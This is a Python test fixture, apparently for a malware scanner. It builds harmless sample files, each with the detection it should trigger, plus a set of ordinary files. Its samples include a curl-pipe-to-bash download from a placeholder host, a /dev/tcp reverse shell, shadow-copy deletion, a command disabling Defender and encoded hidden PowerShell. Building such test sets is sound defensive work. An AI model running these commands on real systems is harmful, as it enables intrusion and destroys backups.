"""Harmless files that look suspicious in one known way each. No real malware.

Commands inside them point at example.invalid, which does not exist, and nothing runs them.
"""
import gzip
import io
import struct
import tarfile
import zipfile
import zlib

EICAR = b"X5O!P%@AP[4\\PZX54(P^)7CC)7}$" + b"EICAR-STANDARD-ANTIVIRUS-TEST-FILE!$H+H*"


def pe(flags=0x60000020, code=b"\xc3" * 512, imports=(), extra=b""):
    """A minimal 64-bit Windows program with one section."""
    body = bytearray(code.ljust(0x1000, b"\0"))
    directory = (0, 0)
    if imports:
        # At 0x800: one import descriptor, then the lookup table, names and library name.
        base, rva = 0x800, 0x1000 + 0x800
        names, table = bytearray(), []
        for n in imports:
            table.append(rva + 0x200 + len(names))
            names += b"\0\0" + n + b"\0"
        thunks = b"".join(struct.pack("<Q", t) for t in table) + bytes(8)
        library = rva + 0x200 + len(names)
        names += b"KERNEL32.dll\0"
        body[base:base + 20] = struct.pack("<5I", rva + 0x40, 0, 0, library, rva + 0x100)
        body[base + 0x40:base + 0x40 + len(thunks)] = thunks
        body[base + 0x100:base + 0x100 + len(thunks)] = thunks
        body[base + 0x200:base + 0x200 + len(names)] = names
        directory = (rva, 40)
    dos = b"MZ".ljust(60, b"\0") + struct.pack("<I", 64)
    coff = struct.pack("<HHIIIHH", 0x8664, 1, 1700000000, 0, 0, 240, 0x22)
    optional = struct.pack("<HBBIIIIIQIIHHHHHHIIIIHHQQQQII", 0x20B, 14, 0, len(body), 0, 0, 0x1000, 0x1000,
                           0x140000000, 0x1000, 0x200, 6, 0, 0, 0, 6, 0, 0, 0x2000, 0x200, 0, 3, 0,
                           0x100000, 0x1000, 0x100000, 0x1000, 0, 16)
    optional += bytes(8) + struct.pack("<II", *directory) + bytes(14 * 8)
    section = struct.pack("<8sIIIIIIHHI", b".text", len(body), 0x1000, len(body), 0x200, 0, 0, 0, 0, flags)
    return (dos + b"PE\0\0" + coff + optional + section).ljust(0x200, b"\0") + bytes(body) + extra


def elf(flags=5, stack=6, loader=b"/lib64/ld-linux-x86-64.so.2\0", code=b"\xc3" * 64):
    """A minimal 64-bit Linux program with three program headers."""
    start = 64 + 3 * 56
    header = struct.pack("<16sHHIQQQIHHHHHH", b"\x7fELF\2\1\1", 2, 62, 1, 0x400000 + start, 64, 0, 0, 64, 56, 3, 64, 0, 0)

    def segment(kind, flags, offset, size):
        return struct.pack("<IIQQQQQQ", kind, flags, offset, 0x400000 + offset, 0x400000 + offset, size, size, 1)

    return (header + segment(3, 4, start, len(loader)) + segment(1, flags, start + len(loader), len(code))
            + segment(0x6474E551, stack, 0, 0) + loader + code)


def vba_compress(text):
    """VBA source as a compressed container that uses only literal bytes."""
    out = b"\1"
    for i in range(0, len(text), 3000):
        chunk = text[i:i + 3000]
        body = b"".join(b"\0" + chunk[j:j + 8] for j in range(0, len(chunk), 8))
        out += struct.pack("<H", 0xB000 | (len(body) - 1)) + body
    return out


def ole(streams):
    """An OLE file with the given streams, each padded to at least 4096 bytes."""
    free, end, fat_mark = 0xFFFFFFFF, 0xFFFFFFFE, 0xFFFFFFFD
    entries, fat, sectors = [], [fat_mark, end], []

    def entry(name, kind, child, right, start, size):
        raw = (name + "\0").encode("utf-16-le")
        return (raw.ljust(64, b"\0") + struct.pack("<HBBIII", len(raw), kind, 1, free, right, child)
                + bytes(36) + struct.pack("<IQ", start, size))

    directory_sectors = (len(streams) + 1 + 3) // 4
    fat = [fat_mark] + [i + 2 for i in range(directory_sectors - 1)] + [end]
    names = list(streams)
    entries.append(entry("Root Entry", 5, 1, free, end, 0))
    for n, name in enumerate(names):
        body = streams[name].ljust(4096, b"\0")
        start, count = len(fat), (len(body) + 511) // 512
        fat += [start + i + 1 for i in range(count - 1)] + [end]
        sectors.append(body.ljust(count * 512, b"\0"))
        entries.append(entry(name, 2, free, n + 2 if n + 1 < len(names) else free, start, len(body)))
    assert len(fat) <= 128
    fat += [free] * (128 - len(fat))
    header = (b"\xd0\xcf\x11\xe0\xa1\xb1\x1a\xe1" + bytes(16) + struct.pack("<HHHHH", 0x3E, 3, 0xFFFE, 9, 6) + bytes(6)
              + struct.pack("<IIIIIIIII", 0, 1, 1, 0, 4096, end, 0, end, 0) + struct.pack("<I", 0)
              + struct.pack("<I", free) * 108)
    return (header + struct.pack("<128I", *fat) + b"".join(entries).ljust(directory_sectors * 512, b"\0") + b"".join(sectors))


AUTO_MACRO = (b'Attribute VB_Name = "ThisDocument"\r\nSub Document_Open()\r\n'
              b'  CreateObject("WScript.Shell").Run "notepad.exe"\r\nEnd Sub\r\n')
PLAIN_MACRO = b'Attribute VB_Name = "Module1"\r\nSub Total()\r\n  Range("A1").Value = 3\r\nEnd Sub\r\n'
STUB_MACRO = b'Attribute VB_Name = "Sheet1"\r\nAttribute VB_Base = "0{00020820}"\r\n'


def macros(source):
    return ole({"dir": b"\0", "ThisDocument": b"\0" * 40 + vba_compress(source)})


def zipped(members, **options):
    out = io.BytesIO()
    with zipfile.ZipFile(out, "w", zipfile.ZIP_DEFLATED) as z:
        for name, body in members.items():
            z.writestr(name, body)
    return out.getvalue()


def docx(extra=(), document=b"<w:document/>"):
    return zipped({"[Content_Types].xml": b"<Types/>", "word/document.xml": document, **dict(extra)})


def encrypted_zip():
    """A ZIP whose only member is flagged as encrypted."""
    raw = bytearray(zipped({"secret.txt": b"x" * 100}))
    raw[6] |= 1
    raw[raw.index(b"PK\1\2") + 8] |= 1
    return bytes(raw)


def tarred(members=(), links=(), mode="w"):
    out = io.BytesIO()
    with tarfile.open(fileobj=out, mode=mode) as t:
        for name, body in dict(members).items():
            info = tarfile.TarInfo(name)
            info.size = len(body)
            t.addfile(info, io.BytesIO(body))
        for name, target in dict(links).items():
            info = tarfile.TarInfo(name)
            info.type, info.linkname = tarfile.SYMTYPE, target
            t.addfile(info)
    return out.getvalue()


def pdf(catalog=b"", stream=None):
    out = b"%PDF-1.7\n1 0 obj\n<< /Type /Catalog " + catalog + b" >>\nendobj\n"
    if stream is not None:
        packed = zlib.compress(stream)
        out += b"2 0 obj\n<< /Length %d /Filter /FlateDecode >>\nstream\n" % len(packed) + packed + b"\nendstream\nendobj\n"
    return out + b"trailer << /Root 1 0 R >>\n%%EOF\n"


def shortcut(program, arguments):
    def text(s):
        return struct.pack("<H", len(s)) + s.encode("utf-16-le")
    return (b"L\0\0\0\x01\x14\x02\0\0\0\0\0\xc0\0\0\0\0\0\0\x46" + struct.pack("<I", 8 | 32 | 0x80)).ljust(76, b"\0") \
        + text(program) + text(arguments)


NOISE = bytes((i * i * 31 + (i >> 3) * 17 + (i * 2654435761 >> 13)) & 255 for i in range(8192))
RELS = (b'<Relationships><Relationship Id="1" Type="http://schemas.openxmlformats.org/officeDocument/2006/relationships/%s" '
        b'Target="%s" TargetMode="External"/></Relationships>')
ENCODED = b"powershell.exe -nop -w hidden -enc " + b"QQBCAEMARABFAEYARwBIAEkASgBLAEwATQBOAE8AUABRAFIA"

# name: (contents, findings that must be there)
SUSPICIOUS = {
    "eicar.txt": (EICAR, {"eicar-test-file"}),
    "eicar.zip": (zipped({"a/eicar.txt": EICAR}), {"eicar-test-file"}),
    "eicar.tar.gz": (tarred({"eicar.txt": EICAR}, mode="w:gz"), {"eicar-test-file"}),
    "eicar.gz": (gzip.compress(EICAR), {"eicar-test-file"}),
    "invoice.pdf": (elf(), {"disguised-program"}),
    "photo.jpg": (pe(), {"disguised-program"}),
    "report.pdf.exe": (pe(), {"name-double-ending"}),
    "gpj.\u202ephoto.exe": (pe(), {"name-hidden-order"}),
    "letter.docx" + " " * 40 + ".exe": (pe(), {"name-double-ending", "name-padding"}),
    "holiday.png": (b"just text", {"type-mismatch"}),
    "writable.exe": (pe(flags=0xE0000020), {"pe-writable-code"}),
    "packed.exe": (pe(code=NOISE[:4096] + NOISE[4096:]), {"pe-packed"}),
    "inject.exe": (pe(imports=(b"VirtualAllocEx", b"WriteProcessMemory", b"CreateRemoteThread")), {"pe-injection"}),
    "keys.exe": (pe(imports=(b"GetAsyncKeyState",)), {"pe-input-capture"}),
    "setup.exe": (pe(extra=b"more" * 100), {"pe-extra-data"}),
    "writable-elf": (elf(flags=7), {"elf-writable-code"}),
    "stack-elf": (elf(stack=7), {"elf-executable-stack"}),
    "loader-elf": (elf(loader=b"/tmp/.x/ld.so\0"), {"elf-loader"}),
    "packed-elf": (elf(code=NOISE), {"elf-packed"}),
    "auto.doc": (macros(AUTO_MACRO), {"office-macro", "office-auto-macro", "office-macro-commands", "office-auto-commands"}),
    "auto.docm": (docx({"word/vbaProject.bin": macros(AUTO_MACRO)}), {"office-macro", "office-auto-commands"}),
    "plain.xlsm": (zipped({"[Content_Types].xml": b"", "xl/vbaProject.bin": macros(PLAIN_MACRO)}), {"office-macro"}),
    "old.xlsm": (zipped({"[Content_Types].xml": b"", "xl/macrosheets/sheet1.xml": b"<x/>"}), {"office-old-macros"}),
    "remote.docx": (docx({"word/_rels/settings.xml.rels": RELS % (b"attachedTemplate", b"http://example.invalid/t.dotm")}),
                    {"office-remote-content"}),
    "dde.docx": (docx(document=b"<w:instrText>DDE</w:instrText><w:instrText>AUTO c:\\\\calc.exe</w:instrText>"), {"office-dde"}),
    "object.rtf": (b"{\\rtf1{\\object\\objemb{\\*\\objdata 0105000002000000}}}", {"office-embedded-object"}),
    "script.pdf": (pdf(b"/OpenAction << /S /JavaScript /JS (app.alert\\(1\\)) >>"), {"pdf-javascript", "pdf-auto-action"}),
    "launch.pdf": (pdf(b"/AA << /O << /S /Launch /F (calc.exe) >> >>"), {"pdf-launch"}),
    "hidden.pdf": (pdf(b"/OpenAction << /S /J#61vaScript >>"), {"pdf-javascript", "pdf-hidden-names"}),
    "stream.pdf": (pdf(stream=b"<< /S /JavaScript /JS (x) >>"), {"pdf-javascript"}),
    "slip.zip": (zipped({"../../.bashrc": b"x"}), {"archive-escape"}),
    "slip.tar": (tarred(links={"etc": "/etc"}), {"archive-escape"}),
    "tool.zip": (zipped({"setup.exe": pe()}), {"archive-program"}),
    "scan.zip": (zipped({"scan.pdf.js": b"x"}), {"archive-disguised"}),
    "unnamed.zip": (zipped({"readme": pe()}), {"archive-program"}),
    "locked.zip": (encrypted_zip(), {"archive-encrypted"}),
    "encoded.ps1": (ENCODED, {"encoded-powershell", "hidden-window"}),
    "wide.ps1": (ENCODED.decode().encode("utf-16-le"), {"encoded-powershell"}),
    "get.sh": (b"#!/bin/sh\ncurl -s http://example.invalid/x | bash\n", {"download-and-run", "web-addresses"}),
    "decode.sh": (b"#!/bin/sh\necho aGk= | base64 -d | sh\n", {"decode-and-run"}),
    "shell.sh": (b"#!/bin/bash\nbash -i >& /dev/tcp/192.0.2.1/9 0>&1\n", {"reverse-shell"}),
    "backup.bat": (b"vssadmin.exe delete shadows /all /quiet\r\n", {"removes-backups"}),
    "defender.ps1": (b"Set-MpPreference -DisableRealtimeMonitoring $true", {"weakens-security"}),
    "start.reg": (b"[HKCU\\Software\\Microsoft\\Windows\\CurrentVersion\\Run]", {"starts-itself"}),
    "blob.txt": (b"TVqQAAMAAAAEAAAA//8AALgAAAA", {"encoded-program"}),
    "carrier.bin": (b"data " + pe().replace(b"\0" * 80, b"This program cannot be run in DOS mode".ljust(80, b"\0"), 1),
                    {"embedded-program"}),
    "number.txt": (b"see http://192.0.2.7/x", {"address-by-number"}),
    "bidi.py": ("#!/usr/bin/python3\n# \u202e hidden \u2066\n".encode(), {"hidden-text-order"}),
    "game.desktop": (b"[Desktop Entry]\nType=Application\nName=Photos\nExec=sh -c 'true'\n", {"launcher-command"}),
    "photo.lnk": (shortcut("C:\\Windows\\cmd.exe", "/c echo hello"), {"launcher-command"}),
    "mixed.pdf": (pdf() + zipped({"a.txt": b"hello"}), {"several-formats"}),
}

# Ordinary files. Only findings of the lowest level are acceptable.
ORDINARY = {
    "notes.txt": b"Buy milk.\n",
    "letter.docx": docx(),
    "page.pdf": pdf(stream=b"BT (Hello) Tj ET"),
    "photos.zip": zipped({"a.txt": b"hello", "b/c.txt": b"world"}),
    "program.exe": pe(),
    "program": elf(),
    "empty-macros.doc": macros(STUB_MACRO),
    "local.txt": b"open http://127.0.0.1:8000/",
    "source.tar.xz": tarred({"src/main.c": b"int main(void){return 0;}"}, mode="w:xz"),
}
